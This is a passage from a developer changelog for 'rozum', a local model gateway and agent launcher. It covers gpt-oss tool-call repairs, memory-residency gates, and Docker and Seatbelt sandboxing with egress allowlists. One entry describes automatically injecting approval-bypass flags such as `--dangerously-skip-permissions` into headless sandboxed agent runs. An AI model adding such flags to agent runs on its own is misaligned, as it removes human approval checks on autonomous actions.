  `apply_reasoning_level` unit-tested; `--features mlx-native` compiles + the existing suite green.

## gateway — codex instruction-lean for load-sensitive models (help gpt-oss deliver)
Completed: 2026-06-22

A controlled load bisection (direct to gpt-oss) isolated WHY a capable model can solve a task
but not deliver it under codex: the dominant breaker is **context SIZE, not the V4A format**.
With the easy `write_file` tool, a 30 KB system prompt drops gpt-oss to **0/3** (it emits empty
content, no tool call); a ~20-byte prompt is **3/3**. The V4A format (1/3) and tool count (2/3)
are secondary. Codex's real request: **instructions = 20.9 KB + input = 13 KB + 18 tools** — and
`codex_lean_keep` trimmed only the TOOLS, never the 20.9 KB instructions (the dominant load).

- `codex_effective_instructions(model_id, original)` in `responses_handler` replaces codex's
  instructions with a short focused `LEAN_CODING_PROMPT` **only for load-sensitive models**
  (`model_is_load_sensitive` = gpt-oss). The capable tier (Qwen3.6-35B, fine with the full 21 KB)
  keeps codex's instructions **verbatim → no regression by construction**. The kept tool schemas
  carry the arg shapes, so a short prompt suffices.
- Gated by `ROZUM_CODEX_LEAN` (shares the tool-lean switch); override with `ROZUM_CODEX_LEAN_PROMPT`
  (`0` = never trim, `1` = always). Pure decision `lean_prompt_on` unit-tested (race-free);
  gateway suite 75/75; `--no-default-features` bin build green.
- Refutes the alternative (constrained-decode for gpt-oss): that A/B-broke gpt-oss (0/4) and is
  unneeded — gpt-oss is format-competent unconstrained (4/4 clean); the issue was always LOAD.
  Spec `docs/specs/constrained-gptoss-delivery.md`.

## gateway — memory-pressure watchdog: graceful shedding before the jetsam reboot (BUG-003 runtime half)
Completed: 2026-06-22

The residency gate stops overcommit at *load* time; this handles *runtime* drift
(KV growth on long contexts, the cap-unenforced gguf/mistralrs paths) that can still
creep toward the OS jetsam ladder that rebooted the Mac. New `rozum-core::shed`: reads
the OS memory-pressure level (macOS `kern.memorystatus_vm_pressure_level` — the jetsam
signal) and a pure `should_shed(pressure, inflight, idle)` decision. The gateway
lifecycle watchdog now unloads its OWN idle model under genuine host pressure (it lazily
reloads on the next request) — a reboot becomes graceful degradation. Conservative by
default: never interrupts in-flight work, only an idle model (`ROZUM_GATEWAY_SHED_MIN_IDLE_SECS`,
30s), and Critical-pressure only (`ROZUM_GATEWAY_SHED_ON_WARN=1` for earlier); the sysctl
probe runs only when already idle (no hot-path cost). `ROZUM_GATEWAY_SHED=0` disables.
7 unit tests (decision matrix + reader); gateway 74/74, core 107/107.

## gateway — BUG-003 v2: RAM-ledger residency (admit a fitting 2nd model, not just refuse)
Completed: 2026-06-22

v1's host-residency gate was a hard single-flight — one resident model per host, any
2nd refused. v2 makes it a **RAM budget**: each gateway reserves its estimated
footprint (`residents/<pid>` flock-held file) before loading, and a load is admitted
iff it is the sole resident OR `in_use + footprint ≤ total_ram × RAM_BUDGET_FRAC`
(0.65). A genuinely-small 2nd model co-resides; the case that reboots (two big models
⇒ overcommit) still refuses with a clear, holder-named message. The v1 reasons for
rejecting a ledger are answered: reservation is up-front **under a brief admit lock**
(no free-RAM-read race) and liveness is a **per-pid flock probe** (same death-safety
as v1, no kill-reaper). Footprint is estimated caller-side from the model catalog
(`estimate_model_footprint_bytes`, rozum-core stays model-free); an unknown model gets
a huge estimate so it loads only when the host is empty (conservative). Knobs:
`ROZUM_GATEWAY_RAM_BUDGET_FRAC`/`_BYTES`, `ROZUM_GATEWAY_FOOTPRINT_INFLATE`/`_BASE_MB`.
4 unit tests + real-binary smoke; core 91/91; spec § v2; BUGS.md BUG-003.

## gateway — sampling reproducibility instrument (matrix non-determinism root cause + fix)
Completed: 2026-06-22

The agentic matrix had cells that flipped pass↔fail on a **byte-identical config** —
noise that undermines every reading. Root cause, proven from code **and** live: the
gateway is a faithful pass-through of `temperature`/`top_p`/`top_k` but **never threads
`SamplingParams.seed`**, so the sampler + MLX RNG seed from entropy. Any `temperature>0`
request (Claude Code's main loop sends 1.0; gpt-oss reasoning ~1.0) therefore produces a
different token stream every run → high-entropy trajectories (reasoning, free phrasing,
tool-arg values) flip. A canonical-output prompt stays stable (peaked distribution
collapses temp=1 to argmax), which is why only some cells flip.

Live probe (GLM-4-9B, dense, under the BUG-003 residency guard, N=5): temp=1.0 unseeded
→ **5/5 distinct**; temp=1.0 + `ROZUM_SAMPLING_SEED=42` → **1/5 (deterministic — fixed)**;
temp=0 greedy → 1/5 (dense argmax baseline).

- `apply_determinism_env()` at all three gateway handler sites (`oai_chat`/`responses`/
  `anthropic`), pure unit-tested core `apply_determinism(s, force_greedy, seed)` — both
  knobs **default OFF, byte-for-byte unchanged** unless set:
  - `ROZUM_SAMPLING_SEED=<u64>` — pins the RNG (fills only an unset seed) so a temp>0 run
    replays identically **without** changing temperature (right knob for a stable matrix).
  - `ROZUM_FORCE_GREEDY=1` — forces temp 0/argmax (isolation control; distorts reasoning
    models, so not for the bench).
- `scripts/bench/agentic.sh` exports `ROZUM_SAMPLING_SEED="${ROZUM_SAMPLING_SEED-1234}"`
  → the matrix is reproducible by default (override, or set empty for free sampling).
- `scripts/bench/nondeterminism-probe.sh` — read-only N-identical-POST byte-compare (never
  starts a gateway). Spec `docs/specs/matrix-nondeterminism.md`. 3 tests; 74/74 gateway
  tests green on default + `--no-default-features`.

## gateway — host-wide model-residency gate (stop concurrent-gateway reboots, BUG-003)
Completed: 2026-06-22

The Mac rebooted (2026-06-22 13:41) from a **watchdog kernel panic** — not the
BUG-001 GPU double-free, but whole-system memory overcommit: two matrix runs
overlapped, ~3 model-loaded `rozum gateway` processes ≈61.6 GB on a 36 GiB box →
`vm-compressor-space-shortage` jetsam cascade → `watchdogd` starved 92s → panic.
A dedicated `rozum gateway --port 8300+` (what `agentic.sh` starts) bypasses the
shared-gateway port singleton (8089/`active.json`), so nothing stopped the second
resident model.

Fix: a **host-wide model-residency admission gate** in `crates/rozum-core/src/share.rs`
(`acquire_residency`). Every model-loaded gateway takes an advisory `flock` on
`gateway_dir()/residency.lock` before bringing weights resident and holds it for its
process lifetime (wired into `run_gateway` + `run_launch_dedicated`). Independent of
port/run/worktree, so it catches the dedicated-bench path. A second loader waits up
to `ROZUM_GATEWAY_RESIDENCY_WAIT_SECS` (default 240s, past the matrix teardown
window) then refuses with a clear message naming the holder — a host reboot becomes
a recoverable error. `flock` releases on process death (no stale-lock risk). Escape
hatch `ROZUM_ALLOW_CONCURRENT_RESIDENT=1`. Unit tests + real-binary smoke (held →
refuse+exit 1 before load; free → passes through). BUGS.md BUG-003,
memory `[[project-reboot-watchdog-oom]]`.

## gateway — codex create: handle "whole file as a fake Update-File patch"
Completed: 2026-06-22

One more gpt-oss create shape: a brand-new file (esp. nested `src/main.rs`)
dumped as `*** Update File: <path>` whose body after `@@` is the file's RAW
content with NO diff markers (often inside a broken `apply_patch <<'…'` heredoc
that runs bare → nothing lands). `parse_bare_file_block` detects it (Update File
+ body, zero `+`/`-` markers) and `apply_patch_block_to_fuzz` creates the file
from the verbatim body via the shared `synth_create_command` (absence-guarded,
indentation preserved). A genuine diff bails out to None → patch path unchanged.

Honest scope note: this is one more catch in a long tail. gpt-oss emits the
nested-file create as an OPEN-ENDED variety of malformations (bare-Update-File,
nested-heredoc `cat <<'EOF'…cat>…<<'EOF'` with delimiter collision, chain-of-
thought leaked into tool args, bare `apply_patch`). The gateway can catch them
one by one, but reliable codex×gpt-oss create-from-scratch is not reachable by
gateway translation alone — it's the model wrestling codex's V4A protocol (the
content it produces is valid Rust; the *delivery* is what degrades, far more than
under claude's trivial `Write({path,content})`). See docs/matrix-failure-analysis.md
Finding 5.

## gateway — codex create-from-scratch: handle patch-based create shapes
Completed: 2026-06-22

Extended the create-from-scratch handling beyond the explicit `{path, content}`
write-intent (below) to the two PATCH-based create shapes gpt-oss actually emits
most often, both in `apply_patch_block_to_fuzz` so all three delivery paths
(string command, sibling patch, function call) are covered:

1. **`*** Add File:` / `*** Create File:` directives** (the dominant, canonical
   create shape — `*** Create File:` is gpt-oss's variant of the standard V4A
   `*** Add File:`). The lines that follow are the new file's content (bare or
   `+`-prefixed); each becomes a real write. Multi-file patches handled.
2. **`*** Update File:` against an absent file** — the model labels a brand-new
   file an "Update" with a bogus `---` old-side; `patch` can't update a missing
   file. Detected (additions present, no real removed/context content) and
   written from the `+` lines.

Both go through a shared `synth_create_command`: `[ -e path ] || { mkdir -p …;
cat > path <<'ROZUM_CREATE_EOF' … }` — written verbatim, only when absent (a
re-sent create is an idempotent no-op, never clobbers a real edit). Genuine edits
(real removed/context lines) stay byte-identical on the `patch --fuzz` path, so
the `fix` task is unaffected. Validated: 3 unit tests + shell e2e (`cargo run →
olleh`) + live matrix — codex × gpt-oss × `test` flipped 0→1 (first create-from-
scratch green); pairs best with `ROZUM_GPTOSS_TOP_P=0.95` (clips the junk-token
tail that otherwise makes the model emit unparseable shapes). Residual `build`
flake is gpt-oss run-to-run variance, not a gateway gap.

## gateway — codex create-from-scratch: synthesize a real write
Completed: 2026-06-22

Fixed the last codex × gpt-oss residual (matrix Finding 5). Asked to create a
file from scratch, gpt-oss routes a write-intent through the codex shell tool as
`{cmd:"apply_patch", path, content}` where `content` is a whole file (not a
patch); codex runs bare `apply_patch`, drops `path`/`content`, and the file never
lands (`build` rc=143 timeout, `test` pass=0). `normalize_codex_tool_args` now
detects this shape — bare `apply_patch` + a non-patch `{path, content}` — and
synthesizes the real write: `mkdir -p "$(dirname '<path>')"; cat > '<path>'
<<'ROZUM_WRITE_EOF' … ROZUM_WRITE_EOF` (single-quoted heredoc → body verbatim,
no shell expansion). Patch-content still folds to `patch --fuzz`; path-only calls
are left untouched. Unit + shell-e2e validated; full matrix cell deferred behind
a concurrent GLM-4-32B run holding RAM. Spec:
`docs/specs/codex-create-write-synth.md`.

## gateway — opt-in raw Codex tool-call capture
Completed: 2026-06-21

Added `ROZUM_CODEX_TOOL_CAPTURE=1` for the Codex `/v1/responses` gateway path.
When enabled, the existing gateway JSONL log records `codex_tool_inventory` and
`codex_tool_call` events, including raw tool names/arguments and the final
names/arguments returned to Codex after apply-patch reroutes or argument
normalization. The trace is off by default, supports
`ROZUM_CODEX_TOOL_CAPTURE_MAX_BYTES`, and covers both streaming and
non-streaming responses.

## meetings web — model-participant controls
Completed: 2026-06-21

Added a compact model control panel to `rozum meetings web` plus authenticated
`/api/model/status`, `/api/model/start`, and `/api/model/stop` endpoints. The web
process supervises one managed `rozum meetings participant` child for the current
room, passing through model, handle, reply policy, gateway URL, peers, and
persona options to the existing CLI. Status reports running/stopped/exited state,
pid, config, and a best-effort gateway probe; stop kills only the child started
by this web process. Verified with focused web tests, no-default build, and an
isolated live smoke.

## meetings — read-only REST transcript API on the daemon
Completed: 2026-06-21

Added an opt-in read-only HTTP listener to the meeting daemon, enabled by
`ROZUM_WEB_SECRET` and bound by `ROZUM_MEETINGS_REST_BIND` (default
`127.0.0.1:8401`). It exposes `GET /rooms/{name}/days` and
`GET /rooms/{name}/messages/{date}?from=N&count=M`, reading only the daemon
registry, `index.json`, and daily JSONL files. Auth matches `rozum meetings web`
HTTP Basic password gating; no submit, SSE, room creation, model, or UI path is
added. Verified with tempdir HTTP tests, daemon tests, no-default build, and a
temporary-daemon curl smoke.

## engine-spi — dense MLX routes through `drive` (first real production caller)
Completed: 2026-06-21

The dense MLX path now goes through the shared engine-SPI driver `engine::drive` instead of calling
`stream_generation` directly — giving `drive` its first production caller and proving `LocalEngine` on
a real, perf-tuned engine (it had only `FakeEngine` + a stub before). A new `DenseMlxEngine`
(`impl LocalEngine`) carries the already-prefilled state (`run_job` does prefix-reuse prefill outside
the generator) + the borrowed model & KV cache (split-borrow) + sampler params, and its `generate`
dispatches per dense arch (Qwen3 / Qwen3Moe / gpt-oss / Llama / Qwen2 / Gemma3) to build the same
per-arch `Generate` + `PipelinedIds` the old arms did. `run_job` now splits on `is_hybrid_arch`: the 6
dense arches → `drive`; the 2 hybrid arms (Qwen3.6) stay on `stream_generation` because they reclaim
their internal KV/conv cache via `into_cache_and_snapshot` for prefix reuse, which `drive`'s
`Box<dyn Iterator>` return would erase (that's the still-deferred reclaim seam). Builds on the
just-shipped `Send`-relaxation (MLX engine state is `!Send`). **No runtime change** — the value is the
architectural proof + x86 de-risking. Validation: (1) byte-identical by construction — the dense path
builds the identical generator and runs the same `consume_tokens` with identical
meta/prompt_len/seed/repeat_guard/decode/emit; (2) functional — the branch produced correct coherent
greedy output on cached gpt-oss-20b (the analysis channel correctly listing primes `2, 3, 5, 7, 11, …`
before the token cap, exactly as deterministic greedy should); (3) engine unit tests green. The
empirical master-vs-branch raw A/B was attempted but blocked by RAM-starvation from accumulated 11 GB
model loads (an environment limit, not the code), so it rests on the by-construction proof + the
functional run.

## engine-spi — draft the cache-reclaim seam (prefix-reuse engines through `drive`)
Completed: 2026-06-21

A compile- and FakeHybrid-validated DRAFT of the last conceptual gap in the engine SPI: how a
prefix-reuse engine (the MLX hybrid arch — Qwen3.6) would route through the shared `drive` loop
without losing its post-run cache. `LocalEngine::generate`'s `Box<dyn Iterator>` is dropped at
end-of-run, which erases the generator's reclaimable KV/conv cache (MLX reclaims it via
`generator.into_cache_and_snapshot()` → `store.put_hybrid` for next-turn prefix reuse). The draft adds
a `ReclaimStream` trait (`Iterator<Item=Result<u32,String>>` + `type State` + `into_state(self:
Box<Self>) -> State`, mirroring `into_cache_and_snapshot`) and `drive_reclaiming(stream, …) ->
(StopReason, State)`, which drives the stream through the SAME shared `consume_tokens` (borrowed so the
stream survives) then reclaims its state. Two tests prove the cache round-trips through the loop —
directly (`FakeHybridStream`) and through a `Box<dyn ReclaimStream>` trait object. **Deliberately
unwired:** MLX is untouched (hybrid still calls `consume_tokens` directly); the FINAL shape (whether it
folds into `LocalEngine`, the exact `State` bounds, how an engine produces a `ReclaimStream`) is to be
decided against the real x86 engine — the second prefix-reuse-capable engine — which doesn't exist on
M4 yet, so no API is committed. This closes the engine-SPI's design questions on paper and de-risks the
eventual MLX-hybrid + x86 adoption. Spec + the now-`Send`-free trait updated in
`docs/specs/native-engine-spi.md`.

## engine-spi — relax the `LocalEngine` `Send` bound (unblocks `!Send` in-process engines)
Completed: 2026-06-20

Dropped the `Send` requirement from the `LocalEngine` trait and from `generate()`'s returned iterator.
A feasibility map established that this — not the (deferred) cache-reclaim seam — is the real blocker
to routing the MLX path through the shared `engine::drive`: the MLX engine state (model + `Array`s +
KV cache on one Metal stream) is irreducibly `!Send`, pinned to a worker thread for life (the same
reason the GGUF/llama.cpp path calls `consume_tokens` directly). `drive` runs the engine
**synchronously on its own thread** and never moves it across threads, so the `Send` bound only locked
these engines out of the seam for no benefit; engines that *are* `Send` still are. Proven by a new
`drive_accepts_a_not_send_engine` test — an engine holding an `Rc` (so `!Send`) that now implements
`LocalEngine` and runs end-to-end through `drive`, which would not have compiled before. This unblocks
a future `impl LocalEngine` for dense MLX / llama.cpp; the remaining dense-MLX `drive` adoption is a
hot-path `run_job` restructuring of mostly-architectural value (MLX already shares the decode loop via
`consume_tokens`), best done alongside the x86 engine — tracked in SPRINT `engine-spi-dense-mlx-drive`.

## gguf — route through the shared engine loop + fix a 1-token generation bug
Completed: 2026-06-20

Two things. **(1) engine-SPI A3:** the GGUF backend's `generate_blocking` now drives the shared
`crate::engine::consume_tokens` (the engine-SPI decode loop, also used by MLX) via a token iterator
(`std::iter::from_fn` over llama.cpp sample→advance) + a per-token detokenize closure — deleting
GGUF's private ~150-line decode loop and its streaming `ToolUseParser`/`ToolParseEvent`. The SPI is
now proven by **two real engines, not just MLX**. Tool calls + cross-turn-unique ids + the runaway
guard come from the shared loop (no `Send` bound, so the `!Send` `LlamaContext` is fine running
synchronously on the blocking thread — unlike `drive()`).

**(2) Fixed a pre-existing GGUF generation bug surfaced by the e2e:** `get_logits_ith(n_cur - 1)`
used the *absolute* sequence position, but `get_logits_ith` indexes the **last decoded batch** — and
every single-token decode batch holds its token at index 0. So after the first generated token, every
subsequent sample read past the 1-token batch → garbage logits → an end token → **generation stopped
after ~1 token**. GGUF output in rozum was effectively broken (the focus had been MLX). Now the index
is tracked correctly (`n_prompt-1` for the prefill batch, `0` for each decode batch). **Validated
e2e** against `ollama:qwen2.5-coder:7b` (ollama's own runtime confirmed the model is fine): before —
"count to 20" → `"1"`, a tool request → `{"`; after — full `"1 2 3 … 20"` and a correct
`tool_calls: [{name: get_weather, arguments: {"city":"Kyiv"}}]` with a cross-turn-safe id, through
the refactored path. Engine + serving + gguf unit tests green; A/B confirmed the pre-fix behavior was
identical on master (not a regression).

## gguf — cross-turn-unique tool-call ids (fixes Claude Code dropping turns)
Completed: 2026-06-20

The GGUF backend's streaming `ToolUseParser` minted tool-call ids from a per-response counter
(`call_1`, `call_2`, …) that **reset every response**, so ids collided across turns — and Claude Code,
unable to pair a `tool_result` back to a reused id, **drops the turn**. It now mints ids via the shared
`crate::engine::next_tool_call_id()` (a process-monotonic counter, the same one the MLX path uses), so
every tool call across a conversation is unique. This is also the first concrete step of the
engine-SPI's GGUF adoption (sharing an engine helper). Test
`tool_call_ids_are_unique_across_calls_and_consistent_within` (ids are unique across calls, consistent
within a call's Start/Delta/End). The fuller GGUF→`consume_tokens` adoption remains a tracked follow-up
(SPRINT `engine-spi-a3-gguf`).

## sandbox — a `[sandbox]` table in `rozum.toml` (persistent policy beyond env)
Completed: 2026-06-20

The sandbox was env-only (`ROZUM_SANDBOX*`), which can't express path lists. Added a `[sandbox]`
table to `rozum.toml` (`SandboxConfig` on `RuntimeConfig`): `workspace` (extra writable paths beyond
the launch cwd; `"."` = cwd, `"~/…"` = `$HOME`), `read_only` (reference paths — Docker `:ro` mounts;
under Seatbelt a non-writable path is already read-only), `secret_deny` (extra secret dirs appended to
the built-in denylist), `network`, and `backend`. It's loaded in `sandboxed_command` (the unsandboxed
launcher) and merged into the policy via a new `SandboxPolicy::rust_coding_with`. **Env overrides
config** — `ROZUM_SANDBOX_NETWORK`/`ROZUM_SANDBOX_BACKEND` win over the config values, and
`ROZUM_SANDBOX=0` still disables the jail; the config is the persistent default, env the per-launch
override. `SandboxPolicy` gained a `read_only` field rendered as `:ro` binds under Docker (skipping
any path already covered by a writable mount). A missing/malformed `rozum.toml` falls back to env-only
behavior (never breaks the jail). Resource limits stay env-only for now. Verified: config-parse +
read-only-mount + `rust_coding_with` unit tests, and a live smoke (`[sandbox] backend=docker` +
read_only + extra workspace/secret drove a real launch; `ROZUM_SANDBOX_BACKEND=seatbelt` overrode the
config). Completes the model-sandbox config surface — the last (c) item of the sandbox track.

## cascade — `rozum gateway --model cascade[:name]` works from a cold start
Completed: 2026-06-20

The cascade request-surface (`model: "cascade"` / `"cascade:<name>"` / a comma-separated model list
→ a `CascadeBackend`, with named configs from `[cascade.<name>]` in `rozum.toml`) was wired into the
gateway's reload `BackendBuilder` but NOT its initial **startup** build — so `rozum gateway --model
cascade:fast` launched fresh tried to load a literal model named "cascade:fast" and failed with "no
backend"; it only worked after a lazy reload/switch. Fixed by extracting the cascade detection into a
shared `try_cascade_backend` chokepoint that both the startup build (`run_gateway`) and the reload
builder now call, with identical semantics (a `cascade[:name]` spec never falls back to a literal
model; a comma list that fails to build does fall back). A cascade spec takes precedence over
speculative decoding (a draft pairs with one model, not a cascade). Verified: a startup-routing
integration test (cascade:name / bare cascade / comma-list / plain-model all route correctly, using
no-key OpenAI remote tiers that build without I/O) and a live smoke — `rozum gateway --model
cascade:test` with a `[cascade.test]` rozum.toml now boots serving the cascade (startup banner, not
"no backend"). Completes the cascade-router request-surface (the last deferred piece of the 9-phase
cascade work).

## sandbox — no-approval autonomy for jailed headless agents (the "no-noise" principle)
Completed: 2026-06-20

Realizes the model-sandbox "No-noise principle": a sandboxed model should be free to act inside its
allowed paths **without a stream of per-action approval prompts** — the structural jail, not
interactive confirmation, is the safety boundary. `rozum launch` now injects the agent's
approval-bypass flag for HEADLESS invocations when the jail is active: `claude -p` →
`--dangerously-skip-permissions`, `codex exec` → `--dangerously-bypass-approvals-and-sandbox` (whose
own help says it's "intended solely for environments that are externally sandboxed" — exactly this
jail), `opencode run` → `--dangerously-skip-permissions`. This also kills the Codex reject-escalation
retry loop (matrix Finding 1a), where prompts that can't be answered headlessly made the model spin to
the turn cap. Gated three ways for safety: only when the jail is on (never grant no-prompt autonomy
unsandboxed), only for headless invocations (an interactive operator can answer prompts, so those
sessions are untouched), and never overriding an explicit user policy (`--permission-mode`, codex
`-a`/`-s`/`--sandbox`/`--full-auto`, or the flag already present). Previously only the agentic bench
passed these flags by hand; now any `rozum launch` of a sandboxed headless agent gets them. The
decision lives in a pure `autonomy_flag_for` helper (2 unit tests covering jailed/headless/interactive/
explicit-policy/idempotent/basename matching); verified end-to-end that the launched agent actually
receives the flag, and that interactive and `ROZUM_SANDBOX=0` launches do not. Completes the
model-sandbox P3 track.

## sandbox — strict gateway-only egress (no internet) + opencode-under-Docker fix
Completed: 2026-06-20

Closes the last two Docker-backend gaps. **`gateway-strict` egress** (`NetPolicy::GatewayStrict`,
`ROZUM_SANDBOX_NETWORK=gateway-strict`) gives a true egress allowlist: the container reaches the
local model gateway and **nothing else** — no internet, so a misbehaving model can't exfiltrate the
repo or fetch untrusted code. Docker has no native egress-allowlist flag (`--internal` blocks the
host gateway too), so it's enforced IN the container: `to_docker_run_args` adds `--cap-add=NET_ADMIN`
+ `ROZUM_EGRESS=strict`, and the `rozum-agent` entrypoint installs an iptables allowlist (ACCEPT
loopback + established + the resolved host-gateway IP, DROP everything else incl. all IPv6) before
exec'ing the agent. If it can't enforce (missing cap/iptables) it fails loud (exit 70) rather than
run unprotected. On Seatbelt it's identical to `gateway-only` (the SBPL rule is already loopback-
only). Verified on M4 via `rozum launch`: gateway REACHED, `1.1.1.1` BLOCKED (and `gateway-only`
control reaches both). **opencode-under-Docker** now works: its generated `OPENCODE_CONFIG` file is
written under canonical `/tmp` (a toolchain bind mount) instead of `$TMPDIR` — Docker Desktop doesn't
reliably share `/private/var/folders`, which left the config invisible in the container; `/tmp` (host
path == container path) is exposed by the existing mount (verified in the `rozum-agent` image). The
image gained `iptables` + a `/usr/local/bin/rozum-entrypoint.sh` (transparent passthrough unless
strict). 3 new tests (`docker_args_strict_egress_adds_cap_and_marker`, the net-policy parse, and
`opencode_config_lives_under_tmp_so_docker_mounts_it`); the cargo-build-in-jail e2e still passes
through the new entrypoint.

## sandbox — Docker resource limits + a network-policy knob (DoS containment + egress control)
Completed: 2026-06-20

Two hardening levers for the sandbox plus two honest findings. **Resource limits:** the Docker render
now takes `--memory`/`--cpus`/`--pids-limit` (`ROZUM_SANDBOX_DOCKER_{MEMORY,CPUS,PIDS}`) so a runaway
model can't exhaust host RAM/CPU or fork-bomb — memory/cpus are opt-in (heavy builds aren't throttled),
and `--pids-limit` defaults to 2048 as a cheap fork-bomb guard. Verified on M4: a 64 MB cap OOM-kills a
256 MB allocation (rc 137) and a pids cap fails forks past the limit. **Network knob:**
`ROZUM_SANDBOX_NETWORK` (`none` | `gateway-only` (default) | `full`) is now honored by BOTH backends
(`sandboxed_command` previously hard-coded `GatewayOnly`); verified via `rozum launch`: `none` → the
container can't reach the gateway (true zero-egress), `gateway-only` → it can. Also added `wget` to the
`rozum-agent` image (it shipped only `curl`). **Findings recorded (not faked):** (1) there is no simple
Docker flag for true gateway-only-but-no-internet — `--internal` blocks the host gateway too, and Docker
Desktop has no native egress allowlist, so strict containment needs a host/VM firewall or proxy sidecar
(use `network=none` for guaranteed zero-egress meanwhile); (2) opencode's `$TMPDIR` config file isn't
reliably shared into the container by Docker Desktop, so opencode-under-Docker needs an exec_agent
refactor to mount it (claude/codex are env/flag-driven and work). 2 new unit tests
(`docker_args_render_resource_limits_only_when_set`, `net_policy_parse_maps_aliases_and_defaults`).

## sandbox — the `rozum-agent` container image (makes the Docker backend runnable)
Completed: 2026-06-20

The Docker sandbox backend renders correct `docker run` commands, but `default_docker_image()`
pointed at a `rozum-agent:latest` that didn't exist — so a real `rozum launch <agent> … docker`
had nothing to run in. This adds the image: `docker/rozum-agent.Dockerfile` (a `rust` slim base +
git + Node 22 + the three agent CLIs — claude/codex/opencode — on PATH) and `scripts/build-agent-
image.sh` to build it. The agent talks only to the host gateway via `host.docker.internal` (rozum
wires that env at launch), so the image needs no creds and the container is fully ephemeral. One
sharp edge fixed: the `rust` base exposes cargo via `ENV PATH`, but agents commonly build through a
*login* shell (`bash -lc`) that resets PATH and dropped cargo — the image adds `/etc/profile.d/
rust.sh` so `cargo` is found no matter how the agent spawns it. `rozum launch` now also prints a
build hint when the configured image is missing locally, instead of confusingly trying to pull the
unpublished default. **Validated end-to-end on M4 (Docker 29.6):** built the image, then a real
`rozum launch --no-model … docker` ran `cargo new` + `cargo build` + executed the binary *inside* the
container (`Hello, world!`), and the build output round-tripped to the host workspace — the Docker
analog of the Seatbelt P1 "cargo build succeeds" gate (committed as the ignored test
`agent_image_builds_a_crate_in_the_docker_jail`). Known gaps unchanged (BACKLOG): bridge egress under
`gateway-only`, opencode's unmounted config file, no resource limits yet.

## sandbox — Docker container backend (`ROZUM_SANDBOX_BACKEND=docker`)
Completed: 2026-06-20

A second enforcement backend for the agent jail (model-sandbox P3), opt-in alongside the default
macOS Seatbelt. The same `rust-coding` `(path, mode)` policy is now also renderable to a `docker run`
(`SandboxPolicy::to_docker_run_args`): writable paths become `-v <p>:<p>:rw` binds (host path ==
container path so the workspace/cwd line up), the rest of the host filesystem is simply **absent**
(no mount = unreachable, stronger than a Seatbelt deny), secrets that sit under a mounted workspace
are shadowed by an empty `--tmpfs`, and network maps to `--network=none` / `--add-host
host.docker.internal:host-gateway`. The container reaches the host gateway/MLX via
`host.docker.internal` — wired as a **single choke point** (`sandbox_gateway_host()` feeds
`exec_agent`'s `base`, so every Anthropic/OpenAI/codex URL is container-correct with no other change).
Only an allowlist (`SANDBOX_FORWARD_ENV`) is forwarded into the container via `-e NAME`, so host env
doesn't leak. Selected with `ROZUM_SANDBOX_BACKEND=docker` (alias `container`); the image is
operator-supplied (`ROZUM_SANDBOX_DOCKER_IMAGE`, default `rozum-agent:latest`, must carry the agent
CLI on PATH). Unlike Seatbelt (macOS-only), the Docker backend turns the jail on for any OS with a
docker daemon. **Validated on M4 (Docker 29.6):** 4 unit tests on the rendered argv + a real `docker
run busybox` e2e (in-workspace write round-trips to the host; an out-of-mount write does not; a secret
under the mount reads back empty) + a container→host `host.docker.internal` reachability probe + a
full `rozum launch --no-model` container run (the container's stdout surfaced; the env allowlist
forwarded `CLAUDE_CODE_*` while a non-listed host var stayed empty). Known gaps (tracked in BACKLOG):
`gateway-only` still permits bridge egress (use `none` for strict isolation), opencode's config file
isn't mounted yet, and no resource limits. Seatbelt default + behavior unchanged.

## launch — `--no-sandbox` flag (opt out of the agent jail per-launch)
Completed: 2026-06-20

The agent sandbox is ON by default on macOS; the only way to opt out was the `ROZUM_SANDBOX=0`
env var. Added `rozum launch --no-sandbox` as CLI sugar for it: the flag sets `ROZUM_SANDBOX=0`
so `sandbox_workspace()` stays the single place the jail decision lives (no second code path to
drift). It's hoisted by `reorder_launch_args` like the other launch flags, so it works after the
program name too (`rozum launch claude --no-sandbox`); a `--no-sandbox` placed after a `--`
separator is still passed through to the child program unchanged. Help text + 2 reorder unit tests
+ CLI probes (default jailed / `--no-sandbox` unjailed / after-program hoist / after-`--` passthrough)
green. BACKLOG `model-sandbox-seatbelt` item (b) closed; only `rozum.toml [sandbox]` config (c) left.

## gateway/harmony — gpt-oss agentic delivery: recover garbled tool calls + repair broken reads
Completed: 2026-06-19

Deep dissection (RESOLUTION 3 in `docs/matrix-failure-analysis.md`) showed codex × gpt-oss failures
are mostly us DROPPING the model's delivery, not the model failing. Two more fixes on top of the
delivery bridges: (1) **harmony recovery** (`infer_tool_from_body`, default-on) — gpt-oss sometimes
garbles the harmony envelope (drops / detaches the `to=functions.NAME` recipient), so `parse_harmony`
dropped a real tool call and the agent stalled; we now recover the function from the args shape
(`cmd`→exec_command, `patch`/`*** Begin Patch`→apply_patch), with a negative test so prose is never
misrecovered. (2) **read-repair** (`repair_broken_read`, `ROZUM_CODEX_READ_REPAIR`, env-gated) —
reading the file is the decisive success factor, but gpt-oss emits broken `sed` reads that never see
the file; we translate a malformed sed/head/tail read → `cat <file>`. Net full gpt-oss matrix with all
fixes: 12/15 (was 8/15), 0 panics. Refuted (kept as negative results): injecting an apply_patch tool
(conflicts with codex's instruction format → worse) and `ROZUM_GPTOSS_TOP_P` (within noise).

## models — focus the catalog on two models; older ones move to an opt-in fallback
Completed: 2026-06-19

The `RECOMMENDED` catalog (the launch picker + `rozum models list --remote` + the `list_models`
builtin) now surfaces only the two models we actively run: **Qwen3.6-35B-A3B-4bit** (strongest local
agentic coder) and **gpt-oss-20b-MXFP4-Q4** (OpenAI reasoning MoE). The seven older / niche models
(Qwen3-30B-A3B, Qwen3.6-27B, 35B-A3B-DWQ, Qwen3-Coder-30B, Qwen2.5-Coder-32B/7B, Qwen3-4B) moved to a
new `EXTRA` fallback list — shown with `rozum models list --all` and still launchable any time via
`--model <spec>` (the catalog is a curated picker list, not a whitelist). The agentic bench default
(`agentic.sh DEFAULT_MODELS`) is now these two. Separately, the on-disk weights for everything except
the two kept models were removed (HF cache + Ollama), freeing ~131 GB (163 → 32 GB).

## gateway — re-route gpt-oss's `apply_patch` *function* call to exec_command (codex)
Completed: 2026-06-18

gpt-oss (trained on OpenAI's tool surface) emits `apply_patch` as a **function** call, but codex —
for the rozum-served local-model config — offers apply_patch only as a **shell command**, so codex
rejected it (`error=unsupported call: apply_patch`) and the edit was silently lost. This was the last
clean gateway barrier behind `codex × gpt-oss`'s edit failures. `src/gateway.rs` now re-routes it
(`rewrite_apply_patch_function_args` + the Responses streaming/collect paths): when the model calls
`apply_patch` as a function **and codex didn't offer apply_patch as a tool** (`apply_patch_is_tool`,
